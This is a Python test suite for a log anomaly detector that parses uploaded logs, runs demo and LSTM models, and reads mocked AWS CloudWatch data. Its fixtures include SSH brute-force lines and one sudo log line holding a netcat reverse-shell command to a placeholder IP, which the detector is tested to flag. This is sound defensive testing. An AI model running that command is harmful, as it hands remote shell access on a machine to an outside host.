"""Automated test suite for AI Cloud Log Anomaly Detector."""

from __future__ import annotations

import json
import tempfile
import unittest
from datetime import datetime, timedelta, timezone
from pathlib import Path
from unittest.mock import MagicMock, patch

from aws.cloudwatch import check_aws_connectivity, fetch_log_events, list_log_groups
from config import DEMO_MODELS, REAL_MODELS
from models.predictor import predict_logs, run_detection_pipeline
from models.real_models import MissingModelArtifactError, load_real_evaluation_metrics
from preprocessing.processor import parse_uploaded_file, preprocess_logs


class TestLogParsingAndPreprocessing(unittest.TestCase):
    def test_csv_upload_parsing_and_pipeline(self) -> None:
        csv_data = (
            "timestamp,level,host,message\n"
            "2026-12-13T10:00:00Z,INFO,srv-1,Accepted publickey for ubuntu from 10.0.0.5 port 22 ssh2\n"
            "2026-12-13T10:00:05Z,WARN,srv-1,Failed password for invalid user admin from 185.220.101.44 port 5511\n"
            "2026-12-13T10:00:10Z,WARN,srv-1,Failed password for invalid user admin from 185.220.101.44 port 5512\n"
            "2026-12-13T10:00:15Z,WARN,srv-1,Failed password for root from 185.220.101.44 port 5513\n"
        ).encode("utf-8")
        res = parse_uploaded_file("sample.csv", csv_data)
        self.assertTrue(res.success)
        self.assertEqual(len(res.records), 4)

        processed = preprocess_logs(res.records, source_name="Manual Upload (CSV)")
        self.assertEqual(len(processed.records_df), 4)
        self.assertEqual(processed.sequences.shape, (4, processed.sequence_length, len(processed.feature_names)))

    def test_json_upload_parsing(self) -> None:
        payload = json.dumps(
            {
                "events": [
                    {"timestamp": "2026-12-13T10:01:00Z", "message": "Health check passed status=200"},
                    {"timestamp": "invalid-ts", "message": "iam:AttachRolePolicy by user dev on ProdAdminRole"},
                ]
            }
        ).encode("utf-8")
        res = parse_uploaded_file("cloudwatch.json", payload)
        self.assertTrue(res.success)
        self.assertEqual(len(res.records), 2)

        processed = preprocess_logs(res.records, source_name="Manual Upload (JSON)")
        self.assertEqual(processed.stats["valid_timestamps"], 1)
        self.assertEqual(processed.stats["missing_or_invalid_timestamps"], 1)

    def test_txt_upload_syslog_and_iso(self) -> None:
        txt_data = (
            "Dec 13 10:15:01 web-01 sshd[123]: Accepted publickey for deploy from 10.0.1.5 port 22 ssh2\n"
            "2026-12-13T10:15:10Z [ERROR] kernel: [UFW BLOCK] SRC=203.0.113.9 port scan detected\n"
        ).encode("utf-8")
        res = parse_uploaded_file("syslog.txt", txt_data)
        self.assertTrue(res.success)
        self.assertEqual(len(res.records), 2)

    def test_empty_and_invalid_files(self) -> None:
        self.assertFalse(parse_uploaded_file("empty.csv", b"").success)
        self.assertFalse(parse_uploaded_file("bad.exe", b"MZ\x00\x01").success)
        self.assertFalse(parse_uploaded_file("binary.txt", b"\x00\x00\xff\xfe").success)
        self.assertFalse(parse_uploaded_file("bad.json", b"{not valid json").success)
        self.assertFalse(parse_uploaded_file("incompatible.csv", b"foo,bar\n1,2\n").success)


class TestDemoAndRealModels(unittest.TestCase):
    def setUp(self) -> None:
        self.records = [
            {"timestamp": "2026-12-13T10:00:00Z", "message": "systemd[1]: Started healthcheck service."},
            {"timestamp": "2026-12-13T10:00:05Z", "message": "sshd[10]: Failed password for invalid user admin from 185.220.101.44"},
            {"timestamp": "2026-12-13T10:00:10Z", "message": "sshd[11]: Failed password for invalid user admin from 185.220.101.44"},
            {"timestamp": "2026-12-13T10:00:15Z", "message": "sshd[12]: Failed password for root from 185.220.101.44"},
            {"timestamp": "2026-12-13T10:00:20Z", "message": "sudo[15]: www-data : COMMAND=/bin/bash -i nc -e 203.0.113.99 4444"},
        ]

    def test_all_demo_models_deterministic(self) -> None:
        for model_name in DEMO_MODELS:
            batch1 = run_detection_pipeline(self.records, "UnitTest", model_name, model_mode="demo")
            batch2 = run_detection_pipeline(self.records, "UnitTest", model_name, model_mode="demo")
            self.assertTrue(batch1.is_simulated)
            self.assertEqual(len(batch1.predictions), len(self.records))
            self.assertEqual(
                [p["anomaly_score"] for p in batch1.predictions],
                [p["anomaly_score"] for p in batch2.predictions],
            )
            # First benign message normal; final shell/reverse-shell + burst anomalous
            self.assertEqual(batch1.predictions[0]["prediction"], "Normal")
            self.assertEqual(batch1.predictions[-1]["prediction"], "Anomaly")

    def test_real_mode_missing_artifacts_raises_explicit_error(self) -> None:
        processed = preprocess_logs(self.records, source_name="UnitTest", pipeline_mode="real")
        for rm in REAL_MODELS:
            with self.assertRaises(MissingModelArtifactError):
                predict_logs(processed, model_name=rm, model_mode="real")

    def test_real_mode_end_to_end_with_mock_torchscript_artifact(self) -> None:
        import joblib
        import torch
        from sklearn.preprocessing import StandardScaler
        from models.real_models import run_real_model
        from preprocessing.processor import DEMO_FEATURE_COLUMNS

        class TinyLSTM(torch.nn.Module):
            def __init__(self, in_dim: int) -> None:
                super().__init__()
                self.lstm = torch.nn.LSTM(in_dim, 8, batch_first=True)
                self.fc = torch.nn.Linear(8, 1)

            def forward(self, x: torch.Tensor) -> torch.Tensor:
                out, _ = self.lstm(x)
                return self.fc(out[:, -1, :])

        with tempfile.TemporaryDirectory() as tmpdir:
            art = Path(tmpdir)
            model = torch.jit.script(TinyLSTM(len(DEMO_FEATURE_COLUMNS)))
            torch.jit.save(model, str(art / "lstm_model.pt"))

            scaler = StandardScaler().fit([[0.0] * len(DEMO_FEATURE_COLUMNS), [1.0] * len(DEMO_FEATURE_COLUMNS)])
            joblib.dump(scaler, art / "lstm_scaler.joblib")
            (art / "lstm_config.json").write_text(
                json.dumps(
                    {
                        "model_name": "LSTM",
                        "sequence_length": 6,
                        "threshold": 0.5,
                        "feature_columns": DEMO_FEATURE_COLUMNS,
                    }
                ),
                encoding="utf-8",
            )
            processed = preprocess_logs(
                self.records,
                source_name="UnitTest Real",
                pipeline_mode="real",
                sequence_length=6,
                feature_columns=DEMO_FEATURE_COLUMNS,
                scaler=scaler,
            )
            res = run_real_model(processed, "LSTM", artifacts_dir=art)
            self.assertFalse(res["is_simulated"])
            self.assertEqual(len(res["predictions"]), len(self.records))
            self.assertIsNone(res["predictions"][0]["severity"])

    def test_real_evaluation_metrics_missing_returns_none(self) -> None:
        with tempfile.TemporaryDirectory() as tmpdir:
            self.assertIsNone(load_real_evaluation_metrics(Path(tmpdir)))


class TestAWSCloudWatchIntegration(unittest.TestCase):
    def test_missing_credentials_handled_without_crash(self) -> None:
        from botocore.exceptions import NoCredentialsError

        with patch("aws.cloudwatch._build_session", side_effect=NoCredentialsError()):
            status = check_aws_connectivity("us-east-1")
            self.assertFalse(status.connected)
            self.assertEqual(status.error_code, "NoCredentialsError")

    def test_mocked_aws_flow_passes_through_shared_pipeline(self) -> None:
        mock_sts = MagicMock()
        mock_sts.get_caller_identity.return_value = {"Account": "123456789012"}

        mock_logs = MagicMock()
        mock_paginator = MagicMock()
        mock_paginator.paginate.return_value = [
            {"logGroups": [{"logGroupName": "/aws/lambda/auth", "storedBytes": 2048, "retentionInDays": 14}]}
        ]
        mock_logs.get_paginator.return_value = mock_paginator
        mock_logs.filter_log_events.return_value = {
            "events": [
                {
                    "timestamp": int(datetime(2026, 12, 13, 10, 0, tzinfo=timezone.utc).timestamp() * 1000),
                    "message": "Failed password for invalid user admin from 185.220.101.44",
                    "logStreamName": "stream-1",
                    "eventId": "evt-1",
                }
            ],
            "searchedLogStreams": [{"logStreamName": "stream-1"}],
        }

        mock_session = MagicMock()
        mock_session.client.side_effect = lambda svc, **kwargs: mock_sts if svc == "sts" else mock_logs

        with patch("aws.cloudwatch._build_session", return_value=(mock_session, "UnitTest")):
            status = check_aws_connectivity("us-east-1")
            self.assertTrue(status.connected)
            self.assertEqual(status.account_masked, "********9012")

            ok, groups, _ = list_log_groups("us-east-1")
            self.assertTrue(ok)
            self.assertEqual(groups[0].name, "/aws/lambda/auth")

            end = datetime(2026, 12, 13, 11, 0, tzinfo=timezone.utc)
            start = end - timedelta(hours=1)
            fetch_res = fetch_log_events("us-east-1", "/aws/lambda/auth", start, end)
            self.assertTrue(fetch_res.success)
            self.assertEqual(len(fetch_res.records), 1)

            batch = run_detection_pipeline(fetch_res.records, "AWS CloudWatch", "Demo LSTM", "demo")
            self.assertEqual(batch.stats["total_records"], 1)


if __name__ == "__main__":
    unittest.main(verbosity=2)
